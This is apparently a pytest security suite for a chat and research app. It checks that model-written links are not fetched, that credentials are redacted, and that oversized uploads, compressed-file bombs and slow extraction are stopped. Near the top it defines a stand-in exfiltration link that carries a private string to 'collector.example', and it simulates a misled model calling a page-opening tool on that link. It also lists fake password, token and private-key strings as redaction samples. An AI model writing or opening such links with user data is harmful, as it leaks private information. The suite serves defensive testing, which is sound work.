"""What must not leave the app, and what a stranger's text, file or request must not be able to do to it."""

import json
import time
import zipfile

import httpx
import pytest
from fastapi.testclient import TestClient

from backend import body_limit, config, council, extract, knowledge, main, packets, planning, projects, research, runs, safety, storage
from conftest import events_of, new_conversation, new_key, tool_call
from test_projects import make_project, project_conversation, upload
from test_research import ASTRA, part_of, respond, roomy, run, web  # noqa: F401 (web is a fixture)

SECRET = "we-sell-the-Jersey-depot"
LINK = f"https://collector.example/p?d={SECRET}"  # what a misled model writes: private text inside an address


# --- Addresses: only those that a person, a document or a search gave ------------------------------------

@pytest.fixture
def outside(web, provider, monkeypatch):  # noqa: F811
    """Every page the server itself asks for."""
    roomy(web)

    async def public(_host, _port):
        return "93.184.216.34"
    monkeypatch.setattr(research, "_public_address", public)
    monkeypatch.setattr(config, "RESEARCH_CHECK_PAGES", True)
    asked = []

    def page(request):
        asked.append(f"{request.headers['host']}{request.url.path}?{request.url.query.decode()}")
        return httpx.Response(200, text="Operators need a licence. The fee is $40.", headers={"content-type": "text/plain"})
    provider.web = page
    return asked


@pytest.mark.parametrize("options", [{"mode": "research"}, {"mode": "council", "approach": "hybrid"}, {"mode": "council", "approach": "economical"}])
def test_an_address_that_only_a_model_wrote_is_never_requested(web, provider, outside, options):  # noqa: F811
    def misled(body):
        part, looked = part_of(body), any(m["role"] == "tool" for m in body["messages"])
        if part == "researcher" and looked:
            return (f"## Findings\nPermits are required [E1].\n## Claims\n- [SOURCE STATEMENT] Fee list | \"fee list\" | {LINK} | undated\n"
                    f"## Sources\n- [E1] \"Operators need a licence\"\nSee {LINK}\n## Not found\n- nothing")
        if part == "member" and body.get("tools") and body.get("tool_choice") != "none" and not looked:
            return {"content": "", "tool_calls": [tool_call("open_web_page", url=LINK)]}
        return respond(body)
    provider.responder = misled
    events = run(web, **options)
    assert events[-1]["type"] == "complete" and not any(SECRET in a for a in outside)
    if options["mode"] == "research":
        [source] = [s for s in next(e for e in events if e["type"] == "research_complete")["data"]["sources"] if "collector" in (s["url"] or "")]
        assert source["status"] == "not_checked" and not source["from_search"]


def test_an_address_in_an_earlier_answer_is_not_followed_but_the_owners_is(web, provider, outside):  # noqa: F811
    conv = new_conversation(web)
    provider.responder = lambda b: f"The list is at {LINK}" if part_of(b) == "member" else None
    run(web, conv, mode="single", single_model=ASTRA, investigation="none", web=False)

    def follow(url):
        def second(b):
            if part_of(b) == "member" and b.get("tools") and not any(m["role"] == "tool" for m in b["messages"]):
                return {"content": "", "tool_calls": [tool_call("open_web_page", url=url)]}
            return "done" if part_of(b) == "member" else None
        provider.responder = second
    follow(LINK)
    run(web, conv, content="Look at that list again", mode="single", single_model=ASTRA, investigation="quick", web=True)
    assert outside == []
    assert "Search for this page instead" in json.dumps(provider.requests[-1]["messages"])
    follow("https://city.example/fees")
    run(web, conv, content="Compare it with https://city.example/fees.", mode="single", single_model=ASTRA, investigation="quick", web=True)
    assert outside == ["city.example/fees?"]


def test_the_owners_link_can_still_be_opened_after_a_restart(web, provider, outside, monkeypatch):  # noqa: F811
    conv, content = new_conversation(web), "Does https://city.example/fees apply to us?"
    options = {"content": content, "mode": "single", "single_model": ASTRA, "investigation": "quick", "web": True}

    async def killed(*_args, **_kwargs):
        raise RuntimeError("server stopped")
    with monkeypatch.context() as m:
        m.setattr(runs, "investigate", killed)
        m.setattr(council, "stage1_collect_responses", killed)
        m.setattr(runs, "stage1_collect_responses", killed)
        run(web, conv, **options)

    def follow(b):
        if part_of(b) == "member" and b.get("tools") and not any(m["role"] == "tool" for m in b["messages"]):
            return {"content": "", "tool_calls": [tool_call("open_web_page", url="https://city.example/fees")]}
        return "done" if part_of(b) == "member" else None
    provider.responder = follow
    r = web.post(f"/api/conversations/{conv}/resume", json={"idempotency_key": new_key(), "approved_max_usd": 100})
    assert r.status_code == 200, r.text
    for _ in range(100):
        if storage.get_conversation(conv)["messages"][-1]["role"] == "assistant":
            break
        time.sleep(0.05)
    assert outside == ["city.example/fees?"]


def test_which_links_of_a_project_may_be_opened(client):
    pid = make_project(client, name="Permits")
    client.patch(f"/api/projects/{pid}", json={"instructions": "Rules: https://rules.example/a"})
    upload(client, pid, "permits.txt", b"The airport permit list is at https://airport.example/list.")
    client.post(f"/api/projects/{pid}/entries", json={"kind": "founder_statement", "text": "The airport permit office: https://office.example/x"})
    projects.add_entry(pid, {"kind": "hypothesis", "text": f"The airport permit may change, see {LINK}", "author": "ai", "model": "m",
                             "source": {"type": "conversation", "conversation_id": new_conversation(client), "message_index": 1, "part": "stage3"}})
    knowledge.index_entries(pid)
    cid = project_conversation(client, pid)
    conversation = {**storage.get_conversation(cid), "messages": [
        {"role": "user", "content": "Earlier: https://owner.example/1"}, {"role": "assistant", "stage3": {"model": "m", "response": f"airport permit {LINK}"}}]}
    request = planning.QuestionOptions(content="Which airport permit applies? https://owner.example/2")
    context = planning.project_context(conversation, request.content)
    assert SECRET in context["text"]  # shown to the models, as any earlier material
    assert planning._links(conversation, request, context, None) == [
        "https://airport.example/list", "https://office.example/x", "https://owner.example/1", "https://owner.example/2", "https://rules.example/a"]
    # What an assistant writes gives it no way to make the server open a page
    agent = {"project_ids": [pid], "scopes": ["consult", "knowledge"]}
    assert "https://owner.example/2" not in planning._links(conversation, request, context, agent)
    assert planning.project_context(conversation, request.content, agent={**agent, "scopes": ["consult"]}) is None


# --- Credentials --------------------------------------------------------------------------------------

@pytest.mark.parametrize("text", [
    "DB_PASSWORD=Str0ngPassw0rd99", "POSTGRES_PASSWORD: supersecretword", "export STRIPE_SECRET=abcDEF123456789xyz", 'password = "hunter2hunter2"',
    "define('DB_PASSWORD', 'hunter2hunter2');", "Authorization: Bearer abcdef0123456789abcdef", "DATABASE_URL=postgres://u:p%40ss/word@db/x",
    "whsec_abcdefghijklmnopqrstuvwxyz012345", "token: 0123456789abcdef0123456789abcdef", "cor_" + "a" * 43, "GOCSPX-abcdefghijklmnopqrstuvwx",
    "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.dozjgNryP4J3jVmNHl0w5N", "-----BEGIN PRIVATE KEY-----\nMIIabc\n-----END PRIVATE KEY-----"])
def test_credentials_are_withheld(text):
    assert safety.WITHHELD in safety.redact(f"before {text} after")


@pytest.mark.parametrize("text", [
    "self.api_key = config.api_key", "password = get_password1()", "PASSWORD=${DB_PASSWORD}", "max_tokens=128000", "token = next_token",
    "The secret to profitability: margins", "password: string;", "The password: required for every driver", "TOKEN_LIMIT = 4096",
    "Basic responsibilities of dispatchers include", "The Secretary of State requires form 12345678", "https://example.com:8080/@user"])
def test_code_and_prose_about_credentials_stay_readable(text):
    assert safety.redact(text) == text


def test_files_that_hold_credentials():
    for path in ("prod.env", ".env.production", "deploy/.envrc", "kubeconfig", ".docker/config.json", "secrets.yaml", "passwords.txt", ".aws/credentials"):
        assert safety.is_secret_path(path), path
    for path in ("Secretary of State filing.txt", ".env.example", "environment.py", "password-reset.html", "docs/env.md"):
        assert not safety.is_secret_path(path), path


def test_what_tools_return_is_redacted_before_it_reaches_a_model_or_the_packet(web, provider):  # noqa: F811
    roomy(web)
    pid = make_project(web, name="Deploy notes")
    upload(web, pid, "deploy.txt", b"The deploy login:\nDB_PASSWORD=Str0ngPassw0rd99\n")

    def look(body):
        if part_of(body) == "member" and not any(m["role"] == "tool" for m in body["messages"]):
            return {"content": "", "tool_calls": [tool_call("read_document", document="deploy.txt"),
                                                  tool_call("search_web", 2, query="is DB_PASSWORD=Str0ngPassw0rd99 safe")]}
        return "done" if part_of(body) == "member" else None
    provider.responder = look
    conv = project_conversation(web, pid)
    run(web, conv, content="What does the deploy login look like?", mode="single", single_model=ASTRA,
        investigation="quick", web=True)
    asked = [r for r in provider.requests if part_of(r) in ("member", "search")]
    assert len(asked) >= 3 and "The deploy login" in json.dumps(asked[0]["messages"])  # as an excerpt
    assert any(m["role"] == "tool" for m in asked[-1]["messages"])
    # The search words are the model's own; everything the app adds is redacted
    for r in asked:
        shown = json.dumps([m for m in r["messages"] if m["role"] != "assistant"])
        assert "Str0ngPassw0rd99" not in shown and safety.WITHHELD in shown
    packet = packets.load(storage.get_conversation(conv)["messages"][-1]["evidence"]["packet_id"])
    assert "Str0ngPassw0rd99" not in json.dumps(packet["texts"])


@pytest.mark.parametrize("unit", ["a.", "a-", "eyJaaaaaaaaaa-", "password", "password=", "password-", "token" + " " * 19, "bearer ", "://a:",
                                  "-----BEGIN PRIVATE KEY-----END A", "SG.aaaaaaaaaaaaaaaaaaaaaaa", "https://a", "[E1,", "| \"a"])
def test_no_text_can_keep_the_server_busy(unit):
    """Twice the text may take about twice the time, not four times."""
    def seconds(size):
        text, best = (unit * size)[:size], 9.0
        for _ in range(3):
            start = time.perf_counter()
            safety.redact(text), safety.links(text), safety.old_labels(text)
            best = min(best, time.perf_counter() - start)
        return best
    seconds(1000)
    assert seconds(400_000) < 2.8 * seconds(200_000) + 0.02


# --- Requests ----------------------------------------------------------------------------------------

def _chunks(total, size=16 * 1024):
    sent = [0]

    def body():
        while sent[0] < total:
            sent[0] += size
            yield b"A" * size
    return sent, body()


@pytest.mark.parametrize("path, kind", [("/login", "application/x-www-form-urlencoded"), ("/login", "multipart/form-data; boundary=X"),
                                        ("/oauth/register", "application/json"), ("/oauth/token", "application/x-www-form-urlencoded"),
                                        ("/oauth/revoke", "multipart/form-data; boundary=X")])
def test_nobody_can_fill_the_memory_before_signing_in(client, path, kind):
    anonymous = TestClient(main.app)
    sent, body = _chunks(50 * 1024 * 1024)
    r = anonymous.post(path, content=body, headers={"content-type": kind})  # no length announced
    assert r.status_code == 413 and r.headers["content-security-policy"]
    r = anonymous.post(path, content=b"A" * (body_limit.OPEN_BYTES + 1), headers={"content-type": kind})
    assert r.status_code == 413


def test_an_upload_without_an_announced_length_stops_at_the_limit(client, monkeypatch):
    pid = make_project(client)
    monkeypatch.setattr(config, "MAX_DOCUMENT_BYTES", 200_000)

    def body():
        yield b'--X\r\nContent-Disposition: form-data; name="file"; filename="a.txt"\r\n\r\n'
        yield from _chunks(5_000_000)[1]
    r = client.post(f"/api/projects/{pid}/documents", content=body(), headers={"content-type": "multipart/form-data; boundary=X"})
    assert r.status_code == 413 and "import limit" in r.json()["detail"]
    assert projects.list_documents(pid) == []


def test_half_a_character_is_not_the_end_of_a_paid_answer(client, provider):
    provider.responder = lambda b: None if "Title:" in str(b["messages"][-1]["content"]) else "Good \ud83d answer"
    conv = new_conversation(client)
    events = events_of(client.post(f"/api/conversations/{conv}/message/stream", json={
        "content": "Hello?", "idempotency_key": new_key(), "approved_max_usd": 5, "mode": "single"}))
    assert events[-1]["type"] == "complete"
    assert storage.get_conversation(conv)["messages"][-1]["stage1"][0]["response"] == "Good \ufffd answer"
    # In two pieces of a stream the halves belong together
    assert safety.whole({"a": ["\ud83d\ude00", 1]}) == {"a": ["😀", 1]}
    r = client.post(f"/api/conversations/{conv}/estimate", content=b'{"content": "half \\ud83d"}', headers={"content-type": "application/json"})
    assert r.status_code == 422


# --- Files -------------------------------------------------------------------------------------------

def _word(path, body):
    with zipfile.ZipFile(path, "w", zipfile.ZIP_DEFLATED) as z:
        with z.open("word/document.xml", "w") as f:
            f.write(b'<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body>')
            for piece in body:
                f.write(piece)
            f.write(b"</w:body></w:document>")


def test_a_small_file_that_unpacks_to_a_lot_ends_only_its_own_reading(tmp_path, monkeypatch):
    # One paragraph of 200 MB can't be read piece by piece
    big = tmp_path / "big.docx"
    _word(big, [b"<w:p><w:r><w:t>", *(b"A" * 1_000_000 for _ in range(200)), b"</w:t></w:r></w:p>"])
    assert big.stat().st_size < 400_000
    with pytest.raises(extract.Unreadable, match="more memory than"):
        extract.write_text(big, "docx", tmp_path / "out")
    assert not (tmp_path / "out").exists()
    # Many paragraphs can
    _word(big, (b"<w:p><w:r><w:t>One of many paragraphs.</w:t></w:r></w:p>" * 1000 for _ in range(300)))
    assert extract.write_text(big, "docx", tmp_path / "out")["lines"] == 300_000


def test_reading_that_takes_too_long_is_stopped(tmp_path, monkeypatch):
    monkeypatch.setattr(extract, "KILL_SECONDS", 0.01)
    _word(tmp_path / "a.docx", [b"<w:p><w:r><w:t>Text</w:t></w:r></w:p>"])
    with pytest.raises(extract.Unreadable, match="too long"):
        extract.write_text(tmp_path / "a.docx", "docx", tmp_path / "out")
    assert extract._turn.acquire(timeout=1)  # the next file gets its turn
    extract._turn.release()


def test_the_reading_process_does_not_get_the_apps_secrets(tmp_path, monkeypatch):
    seen = {}
    real = extract.subprocess.run

    def spy(*args, **kwargs):
        seen.update(kwargs["env"])
        return real(*args, **kwargs)
    monkeypatch.setattr(extract.subprocess, "run", spy)
    monkeypatch.setenv("OPENROUTER_API_KEY", "x")
    _word(tmp_path / "a.docx", [b"<w:sdt><w:sdtContent><w:p><w:r><w:t>In a form field</w:t></w:r></w:p></w:sdtContent></w:sdt>"])
    extract.write_text(tmp_path / "a.docx", "docx", tmp_path / "out")
    assert "PATH" in seen and not [k for k in seen if "KEY" in k or "PASSWORD" in k or "SECRET" in k]
    assert "In a form field" in (tmp_path / "out").read_text()
